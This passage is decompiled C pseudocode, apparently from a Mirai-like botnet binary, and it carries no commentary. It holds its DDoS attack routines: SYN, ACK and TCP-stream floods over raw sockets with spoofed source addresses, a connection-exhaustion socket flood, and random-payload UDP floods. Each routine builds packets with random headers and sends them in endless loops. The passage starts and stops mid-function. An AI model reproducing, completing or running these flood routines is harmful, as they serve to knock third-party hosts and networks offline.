        puVar17[0x21] = 0x11;
        iVar18 = rand_next();
        *(ushort *)(puVar17 + 0x2c) = (ushort)(uVar11 >> 8) | (ushort)(uVar11 << 8);
        *(ushort *)(puVar17 + 0x2e) = (ushort)(uVar12 >> 8) | (ushort)(uVar12 << 8);
        iVar14 = local_2c[0] + 1;
        *(int *)(puVar17 + 0x24) = iVar18;
        if (cVar6 == '\0') {
          iVar18 = 0x3ff - iVar18;
        }
        else {
          iVar18 = *(int *)(puVar17 + 0x10);
        }
        *(int *)(puVar17 + 0x28) = iVar18;
        *(ushort *)(puVar17 + 0x30) =
             (ushort)(byte)((uVar15 + 8) * 0x10000 >> 0x18) | (short)(uVar15 + 8) * 0x100;
      }
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar9 + local_2c[0] * 4);
          iVar14 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar14 + 0x14) < 0x20) {
            iVar14 = __bswapsi2(*(undefined4 *)(iVar14 + 0x10));
            uVar15 = rand_next();
            uVar16 = __bswapsi2(iVar14 + (uVar15 >>
                                         (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(undefined4 *)((int)__buf + 0x10) = uVar16;
          }
          if (iVar19 == -1) {
            uVar16 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar16;
          }
          if (uVar10 == uVar1) {
            sVar7 = rand_next();
            *(short *)((int)__buf + 4) = sVar7;
            *(short *)((int)__buf + 0x1c) = 999 - sVar7;
          }
          if (uVar11 == uVar1) {
            uVar8 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar8;
          }
          if (uVar12 == uVar1) {
            uVar8 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar8;
          }
          if (cVar6 == '\0') {
            uVar16 = rand_next();
          }
          else {
            uVar16 = *(undefined4 *)((int)__buf + 0x10);
          }
          *(undefined4 *)((int)__buf + 0x28) = uVar16;
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x34,uVar13);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar8 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x22) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar8;
          uVar8 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x32) = 0;
          *(undefined2 *)((int)__buf + 0x22) = uVar8;
          uVar8 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                  *(undefined2 *)((int)__buf + 0x30),uVar13 + 8);
          __addr = (sockaddr *)(param_2 + local_2c[0] * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined2 *)((int)__buf + 0x32) = uVar8;
          *(undefined4 *)(param_2 + local_2c[0] * 0x18) = 2;
          sendto(__fd,__buf,uVar13 + 0x34,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_socket @ 00011dc0 ----

void attack_socket(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  int iVar2;
  void *__s;
  uint uVar3;
  int *piVar4;
  long lVar5;
  ssize_t sVar6;
  int extraout_r1;
  uint *puVar7;
  uint __n;
  bool bVar8;
  undefined8 uVar9;
  int local_2fb0 [6];
  sockaddr local_2f98;
  int local_2f88 [32];
  uint local_2f08 [3000];
  uint uStack_28;
  
  uVar1 = attack_get_opt_int(param_3,param_4,0,0x200);
  iVar2 = attack_get_opt_int(param_3,param_4,7,DAT_000120dc);
  __n = uVar1 & 0xffff;
  __s = malloc(uVar1 & 0xffff);
  local_2f98.sa_family = 2;
  local_2f98.sa_data._0_2_ = (ushort)(byte)((uint)iVar2 >> 8) | (ushort)(iVar2 << 8);
  local_2f98.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
  memset(__s,0,uVar1 & 0xffff);
  iVar2 = 1000;
  puVar7 = local_2f08;
  do {
    iVar2 = iVar2 + -1;
    *puVar7 = 0xffffffff;
    puVar7[1] = 0;
    puVar7[2] = 0;
    puVar7 = puVar7 + 3;
  } while (iVar2 != 0);
  do {
    local_2fb0[0] = 0;
    local_2fb0[1] = 4;
    puVar7 = local_2f08;
    do {
      uVar1 = puVar7[1];
      if (uVar1 == 1) {
        memset(local_2f88,0,0x80);
        uVar3 = *puVar7;
        uVar1 = uVar3 + 0x1f;
        if (-1 < (int)uVar3) {
          uVar1 = uVar3;
        }
        local_2f88[(int)uVar1 >> 5] = 1 << (uVar3 & 0x1f);
        local_2fb0[4] = 10;
        local_2fb0[5] = 0;
        local_2fb0[2] = 0;
        local_2fb0[3] = 0;
        iVar2 = __select64(uVar3 + 1,0,local_2f88,0,local_2fb0 + 2);
        if (iVar2 == 1) {
          getsockopt(uVar3,1,4,local_2fb0,(socklen_t *)(local_2fb0 + 1));
          if (local_2fb0[0] != 0) goto LAB_00012010;
          puVar7[1] = 2;
        }
        else {
          if (iVar2 == -1) {
            close(uVar3);
            puVar7[1] = 0;
            puVar7[2] = 0;
          }
          uVar1 = puVar7[2];
          uVar9 = __time64(0);
          iVar2 = (int)((ulonglong)uVar9 >> 0x20);
          bVar8 = uVar1 + 5 < (uint)uVar9;
          if (0 < (int)(iVar2 + (uint)bVar8) != SBORROW4(-iVar2,(uint)bVar8)) {
            close(uVar3);
            puVar7[1] = 0;
            puVar7[2] = 0;
          }
        }
      }
      else if (uVar1 == 2) {
        if (__n == 1) {
          lVar5 = rand();
          __aeabi_idivmod(lVar5,400);
          __n = extraout_r1 + 500U & 0xffff;
        }
        rand_str(__s,__n);
        uVar3 = *puVar7;
        sVar6 = send(uVar3,__s,__n,0x4000);
        if ((sVar6 == -1) && (piVar4 = __errno_location(), *piVar4 != 0xb)) {
LAB_00012010:
          close(uVar3);
          puVar7[1] = 0;
LAB_00011f40:
          puVar7[2] = 0;
        }
      }
      else if (uVar1 == 0) {
        uVar1 = socket(2,1,0);
        *puVar7 = uVar1;
        if (uVar1 != 0xffffffff) {
          uVar3 = fcntl64(uVar1,3,0);
          fcntl64(uVar1,4,uVar3 | 0x800);
          piVar4 = __errno_location();
          *piVar4 = 0;
          iVar2 = connect(uVar1,&local_2f98,0x10);
          if ((iVar2 != -1) || (*piVar4 != 0x73)) {
            close(uVar1);
            goto LAB_00011f40;
          }
          puVar7[1] = 1;
          uVar1 = __time64(0);
          puVar7[2] = uVar1;
        }
      }
      puVar7 = puVar7 + 3;
    } while (puVar7 != &uStack_28);
  } while( true );
}

// ---- attack_tcp_syn @ 000120e0 ----

void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  undefined4 uVar19;
  undefined1 *puVar20;
  uint uVar21;
  sockaddr *__addr;
  void *__buf;
  int iVar22;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  iVar22 = DAT_000125dc + 0x12118;
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,DAT_000125e0);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,DAT_000125e0);
  uVar14 = attack_get_opt_int(param_3,param_4,7,DAT_000125e0);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,DAT_000125e0);
  uVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar22 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar22 + DAT_000125e4));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      uVar13 = uVar13 & 0xffff;
      uVar14 = uVar14 & 0xffff;
      iVar17 = 0;
      while (uVar21 = DAT_000125e0, iVar17 < (int)param_1) {
        local_2c[0] = iVar17;
        puVar20 = (undefined1 *)calloc(0x80,1);
        *(undefined1 **)((int)pvVar11 + iVar17 * 4) = puVar20;
        *puVar20 = 0x45;
        *(undefined2 *)(puVar20 + 2) = 0x3c00;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar20 + 6) = 0x40;
        }
        puVar20[9] = 6;
        *(int *)(puVar20 + 0xc) = iVar22;
        puVar20[1] = uVar1;
        *(undefined4 *)(puVar20 + 0x10) = *(undefined4 *)(iVar17 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar20 + 0x14) = (ushort)(uVar13 >> 8) | (ushort)(uVar13 << 8);
        *(ushort *)(puVar20 + 0x16) = (ushort)(uVar14 >> 8) | (ushort)(uVar14 << 8);
        *(ushort *)(puVar20 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 << 0x10) >> 8);
        puVar20[8] = uVar2;
        *(uint *)(puVar20 + 0x18) = (uVar15 << 0x10) >> 0x18 | (uVar15 & 0xff) << 8;
        *(ushort *)(puVar20 + 0x20) =
             (uVar9 & 1) << 8 | 0xa0 | (uVar8 & 1) << 9 | (uVar7 & 1) << 10 | (uVar6 & 1) << 0xb |
             (uVar5 & 1) << 0xc | (uVar4 & 1) << 0xd | *(ushort *)(puVar20 + 0x20) & 0xc00f;
        *(short *)(puVar20 + 0x28) = (short)DAT_000125e8;
        uVar21 = rand_next();
        iVar17 = (uVar21 & 0xf) + 0x578;
        *(ushort *)(puVar20 + 0x2a) = (ushort)((uint)iVar17 >> 8) | (short)iVar17 * 0x100;
        *(undefined4 *)(puVar20 + 0x2c) = DAT_000125ec;
        uVar19 = rand_next();
        *(undefined4 *)(puVar20 + 0x34) = 0;
        *(undefined4 *)(puVar20 + 0x38) = DAT_000125f0;
        iVar17 = local_2c[0] + 1;
        *(undefined4 *)(puVar20 + 0x30) = uVar19;
      }
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar11 + local_2c[0] * 4);
          iVar17 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar17 + 0x14) < 0x20) {
            iVar17 = __bswapsi2(*(undefined4 *)(iVar17 + 0x10));
            uVar18 = rand_next();
            uVar19 = __bswapsi2(iVar17 + (uVar18 >>
                                         (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(undefined4 *)((int)__buf + 0x10) = uVar19;
          }
          if (iVar22 == -1) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar19;
          }
          if ((uVar12 & 0xffff) == uVar21) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar10;
          }
          if (uVar13 == uVar21) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar10;
          }
          if (uVar14 == uVar21) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar10;
          }
          if (uVar15 == uVar21) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar19;
          }
          if (uVar16 == uVar21) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar19;
          }
          if ((uVar4 & 0xff) != 0) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar10;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar10 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar10;
          uVar10 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar10;
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_ack @ 000125f4 ----

void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  undefined2 uVar12;
  void *pvVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int __fd;
  int iVar20;
  uint uVar21;
  undefined4 uVar22;
  undefined1 *puVar23;
  sockaddr *__addr;
  byte extraout_r3;
  byte bVar24;
  void *__buf;
  int iVar25;
  bool bVar26;
  int local_2c [2];
  
  pvVar13 = calloc(param_1,4);
  iVar25 = DAT_00012b50 + 0x1262c;
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar14 = attack_get_opt_int(param_3,param_4,3,DAT_00012b54);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar15 = attack_get_opt_int(param_3,param_4,6,DAT_00012b54);
  uVar16 = attack_get_opt_int(param_3,param_4,7,DAT_00012b54);
  uVar17 = attack_get_opt_int(param_3,param_4,0x11,DAT_00012b54);
  uVar18 = attack_get_opt_int(param_3,param_4,0x12,DAT_00012b54);
  uVar6 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar8 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  iVar25 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar25 + DAT_00012b58));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar20 != -1) {
      uVar14 = uVar14 & 0xffff;
      uVar15 = uVar15 & 0xffff;
      uVar16 = uVar16 & 0xffff;
      iVar20 = 0;
      while (uVar1 = DAT_00012b54, iVar20 < (int)param_1) {
        local_2c[0] = iVar20;
        puVar23 = (undefined1 *)calloc(DAT_00012b5c,1);
        *(undefined1 **)((int)pvVar13 + iVar20 * 4) = puVar23;
        *puVar23 = 0x45;
        puVar23[1] = uVar2;
        *(ushort *)(puVar23 + 2) =
             (ushort)(byte)((uint)((iVar19 + 0x28) * 0x10000) >> 0x18) |
             (short)(iVar19 + 0x28) * 0x100;
        *(ushort *)(puVar23 + 4) = (ushort)(uVar14 >> 8) | (ushort)(uVar14 << 8);
        puVar23[8] = uVar3;
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar23 + 6) = 0x40;
        }
        *(int *)(puVar23 + 0xc) = iVar25;
        puVar23[9] = 6;
        *(undefined4 *)(puVar23 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar23 + 0x14) = (ushort)(uVar15 >> 8) | (ushort)(uVar15 << 8);
        *(ushort *)(puVar23 + 0x16) = (ushort)(uVar16 >> 8) | (ushort)(uVar16 << 8);
        *(uint *)(puVar23 + 0x18) = (uVar17 << 0x10) >> 0x18 | (uVar17 & 0xff) << 8;
        *(ushort *)(puVar23 + 0x20) =
             (uVar11 & 1) << 8 | 0x50 | (uVar10 & 1) << 9 | (uVar9 & 1) << 10 | (uVar8 & 1) << 0xb |
             (uVar7 & 1) << 0xc | (uVar6 & 1) << 0xd | *(ushort *)(puVar23 + 0x20) & 0xc00f;
        uVar12 = rand_next();
        bVar26 = (uVar8 & 0xff) != 0;
        bVar24 = extraout_r3;
        if (bVar26) {
          bVar24 = puVar23[0x21] | 8;
        }
        *(undefined2 *)(puVar23 + 0x22) = uVar12;
        if (bVar26) {
          puVar23[0x21] = bVar24;
        }
        rand_str(puVar23 + 0x28,iVar19);
        iVar20 = local_2c[0] + 1;
      }
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar13 + local_2c[0] * 4);
          iVar20 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar20 + 0x14) < 0x20) {
            iVar20 = __bswapsi2(*(undefined4 *)(iVar20 + 0x10));
            uVar21 = rand_next();
            uVar22 = __bswapsi2(iVar20 + (uVar21 >>
                                         (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(undefined4 *)((int)__buf + 0x10) = uVar22;
          }
          if (iVar25 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar22;
          }
          if (uVar14 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar12;
          }
          if (uVar15 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar12;
          }
          if (uVar16 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar12;
          }
          if (uVar17 == uVar1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar22;
          }
          if (uVar18 == uVar1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar22;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x28,iVar19);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar12;
          uVar12 = checksum_tcpudp(__buf,(int)__buf + 0x14,
                                   (uint)((iVar19 + 0x14) * 0x10000) >> 0x18 |
                                   (iVar19 + 0x14) * 0x100 & 0xffffU);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar12;
          sendto(__fd,__buf,iVar19 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcpstream @ 00012b60 ----

void attack_tcpstream(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  undefined2 uVar12;
  void *pvVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int __fd;
  int iVar20;
  uint uVar21;
  undefined4 uVar22;
  undefined1 *puVar23;
  sockaddr *__addr;
  byte extraout_r3;
  byte bVar24;
  void *__buf;
  int iVar25;
  bool bVar26;
  int aiStack_2c [2];
  
  pvVar13 = calloc(param_1,4);
  iVar25 = DAT_00012b50 + 0x1262c;
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar14 = attack_get_opt_int(param_3,param_4,3,DAT_00012b54);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar15 = attack_get_opt_int(param_3,param_4,6,DAT_00012b54);
  uVar16 = attack_get_opt_int(param_3,param_4,7,DAT_00012b54);
  uVar17 = attack_get_opt_int(param_3,param_4,0x11,DAT_00012b54);
  uVar18 = attack_get_opt_int(param_3,param_4,0x12,DAT_00012b54);
  uVar6 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar8 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  iVar25 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar25 + DAT_00012b58));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    aiStack_2c[0] = 1;
    iVar20 = setsockopt(__fd,0,3,aiStack_2c,4);
    if (iVar20 != -1) {
      uVar14 = uVar14 & 0xffff;
      uVar15 = uVar15 & 0xffff;
      uVar16 = uVar16 & 0xffff;
      iVar20 = 0;
      while (uVar1 = DAT_00012b54, iVar20 < (int)param_1) {
        aiStack_2c[0] = iVar20;
        puVar23 = (undefined1 *)calloc(DAT_00012b5c,1);
        *(undefined1 **)((int)pvVar13 + iVar20 * 4) = puVar23;
        *puVar23 = 0x45;
        puVar23[1] = uVar2;
        *(ushort *)(puVar23 + 2) =
             (ushort)(byte)((uint)((iVar19 + 0x28) * 0x10000) >> 0x18) |
             (short)(iVar19 + 0x28) * 0x100;
        *(ushort *)(puVar23 + 4) = (ushort)(uVar14 >> 8) | (ushort)(uVar14 << 8);
        puVar23[8] = uVar3;
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar23 + 6) = 0x40;
        }
        *(int *)(puVar23 + 0xc) = iVar25;
        puVar23[9] = 6;
        *(undefined4 *)(puVar23 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar23 + 0x14) = (ushort)(uVar15 >> 8) | (ushort)(uVar15 << 8);
        *(ushort *)(puVar23 + 0x16) = (ushort)(uVar16 >> 8) | (ushort)(uVar16 << 8);
        *(uint *)(puVar23 + 0x18) = (uVar17 << 0x10) >> 0x18 | (uVar17 & 0xff) << 8;
        *(ushort *)(puVar23 + 0x20) =
             (uVar11 & 1) << 8 | 0x50 | (uVar10 & 1) << 9 | (uVar9 & 1) << 10 | (uVar8 & 1) << 0xb |
             (uVar7 & 1) << 0xc | (uVar6 & 1) << 0xd | *(ushort *)(puVar23 + 0x20) & 0xc00f;
        uVar12 = rand_next();
        bVar26 = (uVar8 & 0xff) != 0;
        bVar24 = extraout_r3;
        if (bVar26) {
          bVar24 = puVar23[0x21] | 8;
        }
        *(undefined2 *)(puVar23 + 0x22) = uVar12;
        if (bVar26) {
          puVar23[0x21] = bVar24;
        }
        rand_str(puVar23 + 0x28,iVar19);
        iVar20 = aiStack_2c[0] + 1;
      }
      do {
        for (aiStack_2c[0] = 0; aiStack_2c[0] < (int)param_1; aiStack_2c[0] = aiStack_2c[0] + 1) {
          __buf = *(void **)((int)pvVar13 + aiStack_2c[0] * 4);
          iVar20 = aiStack_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar20 + 0x14) < 0x20) {
            iVar20 = __bswapsi2(*(undefined4 *)(iVar20 + 0x10));
            uVar21 = rand_next();
            uVar22 = __bswapsi2(iVar20 + (uVar21 >>
                                         (uint)*(byte *)(aiStack_2c[0] * 0x18 + param_2 + 0x14)));
            *(undefined4 *)((int)__buf + 0x10) = uVar22;
          }
          if (iVar25 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar22;
          }
          if (uVar14 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar12;
          }
          if (uVar15 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar12;
          }
          if (uVar16 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar12;
          }
          if (uVar17 == uVar1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar22;
          }
          if (uVar18 == uVar1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar22;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x28,iVar19);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar12;
          uVar12 = checksum_tcpudp(__buf,(int)__buf + 0x14,
                                   (uint)((iVar19 + 0x14) * 0x10000) >> 0x18 |
                                   (iVar19 + 0x14) * 0x100 & 0xffffU);
          __addr = (sockaddr *)(aiStack_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar12;
          sendto(__fd,__buf,iVar19 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udprand @ 00012b64 ----

void attack_udprand(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  int *piVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  int *piVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  void *__buf;
  int __fd;
  int iVar10;
  undefined4 uVar11;
  int *piVar12;
  int iVar13;
  sockaddr local_38;
  
  piVar6 = (int *)calloc(param_1,4);
  uVar1 = DAT_00012d64;
  uVar7 = attack_get_opt_int(param_3,param_4,7,DAT_00012d64);
  uVar8 = attack_get_opt_int(param_3,param_4,6,uVar1);
  uVar7 = uVar7 & 0xffff;
  uVar9 = attack_get_opt_int(param_3,param_4,0,0x400);
  cVar3 = attack_get_opt_int(param_3,param_4,1);
  memset(&local_38,0,0x10);
  if ((uVar8 & 0xffff) == uVar1) {
    uVar4 = rand_next();
  }
  else {
    uVar4 = (ushort)(byte)(uVar8 >> 8) | (ushort)((uVar8 & 0xffff) << 8);
  }
  iVar13 = 0;
  while( true ) {
    if ((int)param_1 <= iVar13) {
      if (cVar3 == '\0') {
        uVar7 = 0x32;
        __buf = (void *)(DAT_00012d68 + 0x12d5c);
      }
      else {
        __buf = malloc((uVar1 & uVar9) + 1);
        uVar7 = uVar9 & 0xffff;
        rand_str(__buf,uVar1 & uVar9);
      }
      piVar2 = piVar6;
      do {
        do {
          piVar12 = piVar2;
          piVar2 = piVar6;
        } while (piVar12 == piVar6 + param_1);
        send(*piVar12,__buf,uVar7,0x4000);
        piVar2 = piVar12 + 1;
      } while( true );
    }
    uVar5 = (ushort)(uVar7 >> 8) | (ushort)(uVar7 << 8);
    if (uVar7 == uVar1) {
      uVar5 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar5;
    __fd = socket(2,2,0);
    piVar6[iVar13] = __fd;
    if (__fd == -1) break;
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data._0_2_ = uVar4;
    bind(__fd,&local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar11._0_2_ = param_2[1].sa_family;
      uVar11._2_1_ = param_2[1].sa_data[0];
      uVar11._3_1_ = param_2[1].sa_data[1];
      iVar10 = __bswapsi2(uVar11);
      uVar8 = rand_next();
      uVar11 = __bswapsi2(iVar10 + (uVar8 >> (uint)(byte)param_2[1].sa_data[2]));
      *(undefined4 *)(param_2->sa_data + 2) = uVar11;
    }
    connect(__fd,param_2,0x10);
    iVar13 = iVar13 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_udphex @ 00012d6c ----

void attack_udphex(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  char cVar2;
  ushort uVar3;
  ushort uVar4;
  void *pvVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int __fd;
  int iVar10;
  undefined4 uVar11;
  size_t sVar12;
  int iVar13;
  void *pvVar14;
  sockaddr local_38;
  
  pvVar5 = calloc(param_1,4);
  uVar1 = DAT_00012f80;
  pvVar6 = calloc(param_1,4);
  uVar7 = attack_get_opt_int(param_3,param_4,7,uVar1);
  uVar8 = attack_get_opt_int(param_3,param_4,6,uVar1);
  uVar7 = uVar7 & 0xffff;
  uVar9 = attack_get_opt_int(param_3,param_4,0,DAT_00012f84);
  cVar2 = attack_get_opt_int(param_3,param_4,1);
  memset(&local_38,0,0x10);
  if ((uVar8 & 0xffff) == uVar1) {
    uVar3 = rand_next();
  }
  else {
    uVar3 = (ushort)(byte)(uVar8 >> 8) | (ushort)((uVar8 & 0xffff) << 8);
  }
  iVar13 = 0;
  while( true ) {
    if ((int)param_1 <= iVar13) {
      do {
        for (sVar12 = 0; param_1 != sVar12; sVar12 = sVar12 + 1) {
          pvVar14 = *(void **)((int)pvVar5 + sVar12 * 4);
          if (cVar2 != '\0') {
            rand_str(pvVar14,uVar9 & uVar1);
          }
          send(*(int *)((int)pvVar6 + sVar12 * 4),pvVar14,uVar9 & uVar1,0x4000);
        }
      } while( true );
    }
    rand();
    pvVar14 = calloc(DAT_00012f80,1);
    *(void **)((int)pvVar5 + iVar13 * 4) = pvVar14;
    uVar4 = (ushort)(uVar7 >> 8) | (ushort)(uVar7 << 8);
